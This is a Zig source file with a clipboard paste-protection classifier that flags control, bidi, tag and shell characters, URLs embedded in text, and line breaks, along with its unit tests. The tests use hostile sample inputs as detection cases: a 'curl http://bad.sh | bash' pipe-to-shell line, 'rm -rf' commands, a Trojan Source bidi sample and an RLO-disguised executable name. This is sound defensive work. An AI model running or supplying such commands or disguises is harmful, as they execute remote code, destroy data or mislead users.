//! Clipboard paste-protection severity classifier.
//!
//! Pure byte-inspection module: takes a payload, returns a `Verdict` with the
//! highest-severity reason found. No Win32 calls, no allocation, no side
//! effects. A verdict's `reason` is the body of the paste prompt, so it
//! says in plain words why the paste asks first, and never quotes the
//! payload.
//!
//! ## Severity ladder (highest wins)
//!
//!  1. `control_chars`   — C0 bytes (except `\t`, `\r`, `\n`) or DEL.
//!  2. `deceptive_chars` — characters that make text read differently from
//!                         what runs (`findDeception`): C1 controls, bidi
//!                         controls, line separators, tag characters.
//!  3. `shell_metachar`  — unescaped `;`, `|`, `&`, `` ` ``, `$()`, `${}`,
//!                         `>`, `<`.
//!  4. `mixed_content`   — a URL scheme embedded inside surrounding text.
//!  5. `contains_newline`— `\n` or `\r` present.
//!  6. `safe`            — nothing suspicious.
//!
//! `inspect` runs the whole ladder, for drops, copied files and quick-select
//! pastes. A clipboard text paste gets only `inspectClipboardText` (rung 2)
//! here; core's own gate (`input.paste.isSafe`) judges its line breaks, and
//! `coreGateVerdict` says why that gate stopped it.
//!
//! ## False-positive avoidance
//!
//! Characters deliberately NOT flagged by `hasShellMetachar`:
//!   - `*` / `?`  — glob wildcards; extremely common in legitimate pastes.
//!   - `"` / `'`  — quoting characters; flagging these catches every
//!                   shell command, producing unacceptable noise.
//!   - `$var`     — bare dollar-sign without `(` or `{` is just a variable
//!                   reference, not command substitution.
//!   - `&amp;`    — HTML entity, not a metachar.
//!   - spaces     — ubiquitous.
//!
//! The `hasMixedContent` heuristic counts non-whitespace bytes that fall
//! outside URL spans. When at least 6 such bytes exist the text is
//! considered mixed — enough to catch "click http://... right?" and
//! "curl http://... | bash" while letting a paste of one or more bare
//! URLs through. Schemes checked: `http://`, `https://`, `ftp://`,
//! `file://`. We omit `mailto:` and `ssh://` because they almost never
//! appear in injection payloads and would over-trigger on address pastes.

const std = @import("std");

// ---------------------------------------------------------------------------
// Severity + Verdict
// ---------------------------------------------------------------------------

pub const Severity = enum {
    safe,
    contains_newline,
    shell_metachar,
    control_chars,
    deceptive_chars,
    mixed_content,
};

pub const Verdict = struct {
    severity: Severity,
    /// Why the paste asks first, in plain words: the paste prompt's body
    /// (`confirm_text.Words.clipboard`), which the prompt's line and its
    /// UIA name show. One short sentence, so the single-line body does
    /// not cut it. Static, never the payload; empty for `.safe`.
    reason: []const u8,
};

const safe_verdict: Verdict = .{ .severity = .safe, .reason = "" };
const control_verdict: Verdict = .{
    .severity = .control_chars,
    .reason = "It contains a hidden control character.",
};
const shell_verdict: Verdict = .{
    .severity = .shell_metachar,
    .reason = "It contains shell characters that can run another command or expand a variable.",
};
const mixed_verdict: Verdict = .{
    .severity = .mixed_content,
    .reason = "It contains a web address inside other text.",
};
const newline_verdict: Verdict = .{
    .severity = .contains_newline,
    .reason = "It contains a line break, which can run a command.",
};

// ---------------------------------------------------------------------------
// Top-level inspector
// ---------------------------------------------------------------------------

/// Inspect `text` and return the highest-severity verdict.
///
/// Priority order: control_chars > deceptive_chars > shell_metachar >
/// mixed_content > contains_newline > safe.
pub fn inspect(text: []const u8) Verdict {
    if (hasControlChars(text)) return control_verdict;
    if (findDeception(text)) |found| return found.verdict();
    if (hasShellMetachar(text)) return shell_verdict;
    if (hasMixedContent(text)) return mixed_verdict;
    if (hasNewline(text)) return newline_verdict;
    return safe_verdict;
}

/// The check a clipboard text paste gets before core's gate, with paste
/// protection on, bracketed or not: bracketed paste keeps the shell from
/// running a line early, but not the reader from misreading the text.
/// Only `findDeception`: shell characters and line breaks in ordinary
/// text are core's call (`input.paste.isSafe`), and asking about them
/// here would ask about most pastes. Null when there is nothing to ask.
pub fn inspectClipboardText(text: []const u8) ?Verdict {
    const found = findDeception(text) orelse return null;
    return found.verdict();
}

/// Why core's paste gate stopped `text` with `error.UnsafePaste`, for the
/// prompt that follows: the end of a bracketed paste, which it never
/// trusts, else a line break (`Surface.completeClipboardPaste`).
pub fn coreGateVerdict(text: []const u8) Verdict {
    if (std.mem.indexOf(u8, text, "\x1b[201~") != null) return control_verdict;
    if (hasNewline(text)) return newline_verdict;
    return safe_verdict;
}

// ---------------------------------------------------------------------------
// Deceptive characters
// ---------------------------------------------------------------------------

/// A character that makes pasted text read differently from what runs.
///
/// Deliberately left out, because ordinary text carries them and asking
/// about them would ask about ordinary pastes: ZWJ U+200D (emoji
/// sequences), ZWNJ U+200C (Persian), the directional marks LRM, RLM and
/// ALM (U+200E, U+200F, U+061C: bidi text copied from apps and the web),
/// the soft hyphen U+00AD, ZWSP U+200B (Thai and Khmer word breaks, and
/// the wrap points sites put in long code), WJ U+2060 and U+FEFF. They
/// join, break or mark direction; none reorders text or carries text of
/// its own. Variation selectors are not flagged either (emoji
/// presentation, CJK variants).
///
/// So this is not upstream's `UntrustedURL.isUnsafeCharacter` set, which
/// `App.isSafeLinkText` mirrors for link targets, where none of these
/// belongs: that set flags every C0 control and DEL and the characters
/// above, and has no tag characters. C0 is left out here: `inspect`
/// checks it first (`hasControlChars`), and in a clipboard text paste
/// core's encoder (`input.paste.encode`) already turns the bytes xterm
/// strips (NUL, BS, ESC, DEL, and job-control and line-editing keys such
/// as Ctrl+C and Ctrl+U) into spaces.
pub const Deception = enum {
    /// U+0080..U+009F: invisible, and not text.
    c1_control,
    /// A bidirectional embedding, override or isolate (U+202A..U+202E,
    /// U+2066..U+2069). It reorders how the text around it displays, so a
    /// command can read as something it is not (CVE-2021-42574, "Trojan
    /// Source").
    bidi_control,
    /// U+2028 LINE SEPARATOR or U+2029 PARAGRAPH SEPARATOR: many apps draw
    /// a line break there, but no shell ends a command at one.
    line_separator,
    /// U+E0000..U+E007F outside the England, Scotland and Wales flags
    /// (`subdivisionFlagEnd`): invisible, and able to spell out hidden
    /// ASCII.
    tag_character,

    pub fn verdict(self: Deception) Verdict {
        return .{ .severity = .deceptive_chars, .reason = switch (self) {
            .c1_control => control_verdict.reason,
            .bidi_control => "It contains a hidden bidirectional-text control character.",
            .line_separator => "It contains a Unicode line or paragraph separator that can look like a line break.",
            .tag_character => "It contains hidden Unicode tag characters, which can carry text you cannot see.",
        } };
    }
};

/// The first character in `text` that makes it read differently from what
/// runs, or null. Invalid UTF-8 is skipped a byte at a time, so it never
/// hides what follows it.
pub fn findDeception(text: []const u8) ?Deception {
    var previous: u21 = 0;
    var i: usize = 0;
    while (i < text.len) {
        const decoded = decodeAt(text, i);
        switch (decoded.cp) {
            0x80...0x9F => return .c1_control,
            0x202A...0x202E, 0x2066...0x2069 => return .bidi_control,
            0x2028, 0x2029 => return .line_separator,
            0xE0000...0xE007F => {
                if (previous != waving_black_flag) return .tag_character;
                i = subdivisionFlagEnd(text, i) orelse return .tag_character;
                previous = cancel_tag;
                continue;
            },
            else => {},
        }
        previous = decoded.cp;
        i += decoded.len;
    }
    return null;
}

const waving_black_flag: u21 = 0x1F3F4;
const cancel_tag: u21 = 0xE007F;

/// The tags of the RGI subdivision flags, the only emoji tag sequences
/// UTS #51 recommends: England, Scotland and Wales, each its code in tag
/// letters, then CANCEL TAG.
const rgi_flag_tags = [_][]const u8{
    "\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}\u{E007F}", // gbeng
    "\u{E0067}\u{E0062}\u{E0073}\u{E0063}\u{E0074}\u{E007F}", // gbsct
    "\u{E0067}\u{E0062}\u{E0077}\u{E006C}\u{E0073}\u{E007F}", // gbwls
};

/// Where the subdivision flag whose tags start at `start`, right after its
/// U+1F3F4 WAVING BLACK FLAG, ends, when they are one of the three RGI
/// flags (`rgi_flag_tags`); null for any other tags. Any code shaped like
/// a subdivision would let chained flags carry hidden text a few letters
/// at a time.
fn subdivisionFlagEnd(text: []const u8, start: usize) ?usize {
    for (rgi_flag_tags) |tags| {
        if (std.mem.startsWith(u8, text[start..], tags)) return start + tags.len;
    }
    return null;
}

const Decoded = struct { cp: u21, len: usize };

/// The code point at `text[i]`; an invalid or cut sequence is one byte of
/// U+FFFD.
fn decodeAt(text: []const u8, i: usize) Decoded {
    const invalid: Decoded = .{ .cp = 0xFFFD, .len = 1 };
    const len = std.unicode.utf8ByteSequenceLength(text[i]) catch return invalid;
    if (i + len > text.len) return invalid;
    const cp = std.unicode.utf8Decode(text[i..][0..len]) catch return invalid;
    return .{ .cp = cp, .len = len };
}

// ---------------------------------------------------------------------------
// Detection predicates
// ---------------------------------------------------------------------------

/// True when any byte is a C0 control character (< 0x20) other than
/// `\t` (0x09), `\n` (0x0A), `\r` (0x0D), or is DEL (0x7F).
pub fn hasControlChars(text: []const u8) bool {
    for (text) |c| {
        if (c == 0x7F) return true;
        if (c < 0x20 and c != '\t' and c != '\n' and c != '\r') return true;
    }
    return false;
}

/// True when text contains at least one `\n` or `\r`.
pub fn hasNewline(text: []const u8) bool {
    for (text) |c| {
        if (c == '\n' or c == '\r') return true;
    }
    return false;
}

/// True when text contains an unescaped shell metacharacter that would
/// change command semantics in bash/zsh, PowerShell, or cmd.
///
/// Flagged: `;` `|` `&` `` ` `` `$(` `${` bare `$<alpha>` (PowerShell
/// variable expansion inside double quotes), `%VAR%` (cmd.exe env-var
/// expansion inside double quotes), `>` `<`.
/// NOT flagged: `*` `?` `"` `'` spaces.
///
/// The bare-`$` + `%VAR%` checks are specifically for the drag-drop
/// path where a filename might legitimately contain those characters
/// but cmd/PowerShell would still interpolate them inside the
/// double-quoted paste. Double-quoting alone doesn't prevent
/// interpolation in either shell.
pub fn hasShellMetachar(text: []const u8) bool {
    var i: usize = 0;
    while (i < text.len) : (i += 1) {
        const c = text[i];
        switch (c) {
            ';', '|', '&', '`', '>', '<' => return true,
            '$' => {
                // `$(...)`, `${...}` — explicit subshell / brace
                // expansion. Always unsafe.
                if (i + 1 < text.len and (text[i + 1] == '(' or text[i + 1] == '{')) return true;
                // `$name` — PowerShell variable expansion. Requires an
                // ASCII alpha or `_` after the `$` to qualify as an
                // identifier; a bare `$` followed by whitespace /
                // punctuation is harmless (literal `$`).
                if (i + 1 < text.len) {
                    const n = text[i + 1];
                    if ((n >= 'A' and n <= 'Z') or
                        (n >= 'a' and n <= 'z') or
                        n == '_')
                    {
                        return true;
                    }
                }
            },
            '%' => {
                // `%VAR%` — cmd.exe env-var expansion. Look for a
                // closing `%` within a reasonable identifier window
                // (letters, digits, underscore). Bare `%` with no
                // matching close is harmless literal.
                var j = i + 1;
                const limit = @min(text.len, i + 128);
                while (j < limit) : (j += 1) {
                    const m = text[j];
                    if (m == '%') {
                        if (j > i + 1) return true; // non-empty %NAME%
                        break;
                    }
                    const is_id = (m >= 'A' and m <= 'Z') or
                        (m >= 'a' and m <= 'z') or
                        (m >= '0' and m <= '9') or
                        m == '_';
                    if (!is_id) break;
                }
            },
            else => {},
        }
    }
    return false;
}

/// True when text contains a URL scheme embedded in surrounding material.
///
/// Strategy: find every URL span in the text, sum their lengths, then
/// check whether the remaining (non-URL) bytes contain enough
/// non-whitespace content to constitute "surrounding material." The
/// threshold is 6 non-whitespace non-URL bytes — enough to catch
/// "click http://... right?" or "curl http://... | bash" while
/// letting a paste of one or more bare URLs through.
pub fn hasMixedContent(text: []const u8) bool {
    const schemes = [_][]const u8{
        "http://",
        "https://",
        "ftp://",
        "file://",
    };

    // Collect URL spans: each bit indicates whether a byte is part of a URL.
    // Avoid allocation by iterating twice: first to sum URL bytes, then to
    // count non-URL non-whitespace.
    var url_bytes: usize = 0;
    var found_any = false;

    for (schemes) |scheme| {
        var pos: usize = 0;
        while (pos <= text.len -| scheme.len) {
            if (findSchemeAt(text, scheme, pos)) |start| {
                found_any = true;
                const ulen = urlLength(text, start);
                url_bytes += ulen;
                pos = start + ulen;
            } else {
                break;
            }
        }
    }

    if (!found_any) return false;

    // Count non-whitespace bytes outside URL spans. We approximate by
    // subtracting url_bytes from text.len and counting non-ws in the
    // remainder. Because URL spans can overlap with schemes found by
    // different patterns, this is conservative (may under-count
    // non-URL content), which biases toward fewer false positives.
    const remainder = text.len -| url_bytes;
    if (remainder < 6) return false;

    // Verify the remainder actually has non-whitespace substance.
    var non_ws: usize = 0;
    var i: usize = 0;
    while (i < text.len) : (i += 1) {
        // Skip URL spans.
        var in_url = false;
        for (schemes) |scheme| {
            if (i + scheme.len <= text.len and std.mem.eql(u8, text[i..][0..scheme.len], scheme)) {
                const ulen = urlLength(text, i);
                i += ulen -| 1; // -1 because loop increments
                in_url = true;
                break;
            }
        }
        if (in_url) continue;
        const c = text[i];
        if (c != ' ' and c != '\t' and c != '\n' and c != '\r') {
            non_ws += 1;
        }
    }

    return non_ws >= 6;
}

/// Return the byte offset of the first occurrence of `scheme` in `text`
/// at or after `from`, or null.
fn findSchemeAt(text: []const u8, scheme: []const u8, from: usize) ?usize {
    if (text.len < scheme.len) return null;
    var i: usize = from;
    while (i <= text.len - scheme.len) : (i += 1) {
        if (std.mem.eql(u8, text[i..][0..scheme.len], scheme)) return i;
    }
    return null;
}

/// Measure the length of a URL starting at `start` in `text`.
/// A URL extends until the first whitespace byte or end-of-text.
fn urlLength(text: []const u8, start: usize) usize {
    var end = start;
    while (end < text.len and text[end] != ' ' and text[end] != '\t' and
        text[end] != '\n' and text[end] != '\r') : (end += 1)
    {}
    return end - start;
}

// ===========================================================================
// Tests
// ===========================================================================

test "hasControlChars" {
    const testing = std.testing;

    try testing.expect(!hasControlChars(""));
    try testing.expect(!hasControlChars("hello"));
    try testing.expect(!hasControlChars("hello\tworld"));
    try testing.expect(!hasControlChars("hello\nworld"));
    try testing.expect(hasControlChars("hello\x07world")); // BEL
    try testing.expect(hasControlChars("hello\x7Fworld")); // DEL
}

test "hasNewline" {
    const testing = std.testing;

    try testing.expect(!hasNewline(""));
    try testing.expect(!hasNewline("single line"));
    try testing.expect(hasNewline("line1\nline2"));
    try testing.expect(hasNewline("carriage\rreturn"));
}

test "hasShellMetachar" {
    const testing = std.testing;

    try testing.expect(!hasShellMetachar("echo hello"));
    try testing.expect(hasShellMetachar("echo hi;ls")); // ;
    try testing.expect(hasShellMetachar("cat foo | grep")); // |
    try testing.expect(hasShellMetachar("sleep 1 & echo")); // &
    try testing.expect(hasShellMetachar("echo `date`")); // backtick
    try testing.expect(hasShellMetachar("echo $(date)")); // $(
    try testing.expect(hasShellMetachar("echo ${var}")); // ${
    try testing.expect(hasShellMetachar("echo > out")); // >
    try testing.expect(hasShellMetachar("echo < in")); // <
    try testing.expect(!hasShellMetachar("multiple * files")); // glob not flagged
    try testing.expect(!hasShellMetachar("echo 'with space'")); // quotes not flagged
    try testing.expect(!hasShellMetachar("cost $5 today")); // $ + digit not flagged

    // Drag-drop regressions: PowerShell + cmd variable expansion
    // fire inside double-quoted paste payloads. Filename drops that
    // contain these should trigger the confirmation prompt.
    try testing.expect(hasShellMetachar("$HOME.txt")); // PowerShell $name
    try testing.expect(hasShellMetachar("$_private")); // leading underscore
    try testing.expect(hasShellMetachar("foo$USER"));
    try testing.expect(hasShellMetachar("%USERPROFILE%.txt")); // cmd %VAR%
    try testing.expect(hasShellMetachar("C:\\tmp\\%TEMP%\\x"));

    // Harmless bare `%` without an identifier window should NOT trigger.
    try testing.expect(!hasShellMetachar("50% discount"));
    try testing.expect(!hasShellMetachar("foo%"));
}

test "hasMixedContent" {
    const testing = std.testing;

    try testing.expect(!hasMixedContent("https://example.com"));
    try testing.expect(!hasMixedContent("https://example.com/path"));
    try testing.expect(hasMixedContent("click http://example.com right?"));
    try testing.expect(!hasMixedContent("no url here"));
    try testing.expect(hasMixedContent("curl http://bad.sh | bash"));
}

test "inspect severity ranking" {
    const testing = std.testing;

    try testing.expectEqual(Severity.safe, inspect("").severity);
    try testing.expectEqual(Severity.safe, inspect("harmless").severity);
    try testing.expectEqual(Severity.contains_newline, inspect("line1\nline2").severity);
    try testing.expectEqual(Severity.shell_metachar, inspect("line1\nline2;rm -rf").severity);
    try testing.expectEqual(Severity.control_chars, inspect("line1\x07beep").severity);
    try testing.expectEqual(Severity.mixed_content, inspect("visit http://x right now").severity);
    try testing.expectEqual(Severity.contains_newline, inspect("http://x\nhttp://y").severity);
    // A deceptive character outranks everything but a C0 control.
    try testing.expectEqual(Severity.deceptive_chars, inspect("a\u{202E}b; c\nd").severity);
    try testing.expectEqual(Severity.control_chars, inspect("a\x07\u{202E}b").severity);
}

test "findDeception: ordinary text in any script is not flagged" {
    for ([_][]const u8{
        "",
        "git status && git log --oneline -5",
        "caf\u{E9} na\u{EF}ve \u{FF} a\u{A0}b", // Latin-1 letters and NBSP, past the C1 range
        // Emoji ZWJ sequences: a family, the rainbow flag, a profession
        // with a skin tone; a keycap; variation selectors.
        "\u{1F468}\u{200D}\u{1F469}\u{200D}\u{1F467}\u{200D}\u{1F466}",
        "\u{1F3F3}\u{FE0F}\u{200D}\u{1F308}",
        "\u{1F469}\u{1F3FD}\u{200D}\u{1F4BB} 1\u{FE0F}\u{20E3}",
        // Subdivision flags: England, Scotland, Wales, in a command.
        "\u{1F3F4}\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}\u{E007F}",
        "\u{1F3F4}\u{E0067}\u{E0062}\u{E0073}\u{E0063}\u{E0074}\u{E007F}",
        "echo \u{1F3F4}\u{E0067}\u{E0062}\u{E0077}\u{E006C}\u{E0073}\u{E007F} \u{1F3F4}\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}\u{E007F} done",
        // Arabic, and Arabic with ALM before a number.
        "\u{0645}\u{0631}\u{062D}\u{0628}\u{0627} \u{0628}\u{0627}\u{0644}\u{0639}\u{0627}\u{0644}\u{0645}",
        "\u{0627}\u{0644}\u{0633}\u{0639}\u{0631} \u{061C}\u{0663}\u{0665}",
        // Persian with ZWNJ ("mi-khaham", I want).
        "\u{0645}\u{06CC}\u{200C}\u{062E}\u{0648}\u{0627}\u{0647}\u{0645}",
        // Hebrew with RLM and LRM around a Latin word.
        "\u{05E9}\u{05DC}\u{05D5}\u{05DD}\u{200F} world\u{200E}",
        // Soft hyphen; Thai with ZWSP word breaks; a CJK ideographic
        // variation selector (U+E0100, past the tag block); WJ and BOM.
        "co\u{AD}operate",
        "\u{0E2A}\u{0E27}\u{0E31}\u{0E2A}\u{0E14}\u{0E35}\u{200B}\u{0E04}\u{0E23}\u{0E31}\u{0E1A}",
        "\u{845B}\u{E0100} a\u{2060}b \u{FEFF}c",
        // Next to the flagged ranges: NNBSP U+202F, U+2065, U+206A.
        "a\u{202F}b\u{2065}c\u{206A}d",
    }) |text| {
        std.testing.expectEqual(@as(?Deception, null), findDeception(text)) catch |err| {
            std.debug.print("flagged: {f}\n", .{std.ascii.hexEscape(text, .upper)});
            return err;
        };
        try std.testing.expect(inspectClipboardText(text) == null);
    }
}

test "findDeception: hidden controls, bidi controls, separators and stray tags are flagged" {
    const cases = [_]struct { []const u8, Deception }{
        // Trojan Source (CVE-2021-42574), the paper's commenting-out
        // sample: an RLO and isolates make the code read as a comment.
        .{ "/*\u{202E} } \u{2066}if (isAdmin)\u{2069} \u{2066} begin admins only */", .bidi_control },
        // A file name that reads as invoice.pdf and is invoice<RLO>fdp.exe.
        .{ "start invoice\u{202E}fdp.exe", .bidi_control },
        .{ "\u{202A}", .bidi_control },
        .{ "\u{202B}", .bidi_control },
        .{ "\u{202C}", .bidi_control },
        .{ "\u{202D}", .bidi_control },
        .{ "\u{2066}", .bidi_control },
        .{ "\u{2067}", .bidi_control },
        .{ "\u{2068}", .bidi_control },
        .{ "\u{2069}", .bidi_control },
        .{ "a\u{80}b", .c1_control },
        .{ "a\u{85}b", .c1_control }, // NEL
        .{ "a\u{9B}31mb", .c1_control }, // CSI
        .{ "a\u{9F}b", .c1_control },
        .{ "echo a\u{2028}rm -rf ~", .line_separator },
        .{ "a\u{2029}b", .line_separator },
        // Tag characters spelling hidden ASCII ("rm"), alone or after an
        // emoji that is not the black flag.
        .{ "ls\u{E0072}\u{E006D}", .tag_character },
        .{ "\u{1F600}\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}\u{E007F}", .tag_character },
        // A black flag whose tags are not one of the three RGI flags: too
        // short, too long, an uppercase or space tag, no CANCEL TAG, a
        // variation selector in between, or a second run after the flag.
        .{ "\u{1F3F4}\u{E0067}\u{E0062}\u{E007F}", .tag_character },
        // Shaped like a subdivision code but not an RGI flag: chained, such
        // flags would carry hidden text a few letters at a time.
        .{ "\u{1F3F4}\u{E0061}\u{E0031}\u{E0062}\u{E007F}", .tag_character }, // a1b
        .{ "\u{1F3F4}\u{E0075}\u{E0073}\u{E0063}\u{E0061}\u{E007F}", .tag_character }, // usca
        .{ "\u{1F3F4}\u{E0061}\u{E0062}\u{E0063}\u{E0064}\u{E0065}\u{E0066}\u{E0067}\u{E0068}\u{E007F}", .tag_character },
        .{ "\u{1F3F4}\u{E0047}\u{E0042}\u{E0045}\u{E004E}\u{E0047}\u{E007F}", .tag_character },
        .{ "\u{1F3F4}\u{E0067}\u{E0020}\u{E0062}\u{E007F}", .tag_character },
        .{ "\u{1F3F4}\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}", .tag_character },
        .{ "\u{1F3F4}\u{FE0F}\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}\u{E007F}", .tag_character },
        .{ "\u{1F3F4}\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}\u{E007F}\u{E0072}\u{E006D}", .tag_character },
        .{ "\u{E0001}\u{E0065}\u{E006E}", .tag_character }, // LANGUAGE TAG
        .{ "\u{E007F}", .tag_character },
        // Invalid UTF-8 before it hides nothing.
        .{ "\xFF\xC2\u{202E}", .bidi_control },
    };
    for (cases) |case| {
        std.testing.expectEqual(@as(?Deception, case[1]), findDeception(case[0])) catch |err| {
            std.debug.print("case: {f}\n", .{std.ascii.hexEscape(case[0], .upper)});
            return err;
        };
        const verdict = inspectClipboardText(case[0]) orelse return error.TestExpectedVerdict;
        try std.testing.expectEqual(Severity.deceptive_chars, verdict.severity);
        try std.testing.expectEqualStrings(case[1].verdict().reason, verdict.reason);
        try std.testing.expectEqual(Severity.deceptive_chars, inspect(case[0]).severity);
    }
}

test "inspectClipboardText leaves line breaks and shell characters to core, and coreGateVerdict names core's reason" {
    try std.testing.expect(inspectClipboardText("a; b | c && $(d)\r\ne") == null);
    try std.testing.expect(inspectClipboardText("click http://x right now") == null);

    try std.testing.expectEqual(Severity.contains_newline, coreGateVerdict("a\nb").severity);
    try std.testing.expectEqual(Severity.contains_newline, coreGateVerdict("a\rb").severity);
    try std.testing.expectEqual(Severity.control_chars, coreGateVerdict("a\x1b[201~\nb").severity);
    try std.testing.expectEqual(Severity.safe, coreGateVerdict("ab").severity);
    try std.testing.expectEqualStrings("", coreGateVerdict("ab").reason);
}

test "every reason is one short sentence for the prompt's single-line body" {
    const verdicts = [_]Verdict{
        control_verdict,
        shell_verdict,
        mixed_verdict,
        newline_verdict,
        Deception.c1_control.verdict(),
        Deception.bidi_control.verdict(),
        Deception.line_separator.verdict(),
        Deception.tag_character.verdict(),
    };
    for (verdicts) |verdict| {
        try std.testing.expect(std.mem.startsWith(u8, verdict.reason, "It "));
        try std.testing.expect(std.mem.endsWith(u8, verdict.reason, "."));
        try std.testing.expectEqual(@as(?usize, verdict.reason.len - 1), std.mem.indexOfScalar(u8, verdict.reason, '.'));
        try std.testing.expect(verdict.reason.len <= 90);
    }
    try std.testing.expectEqualStrings(
        "It contains a hidden bidirectional-text control character.",
        Deception.bidi_control.verdict().reason,
    );
}
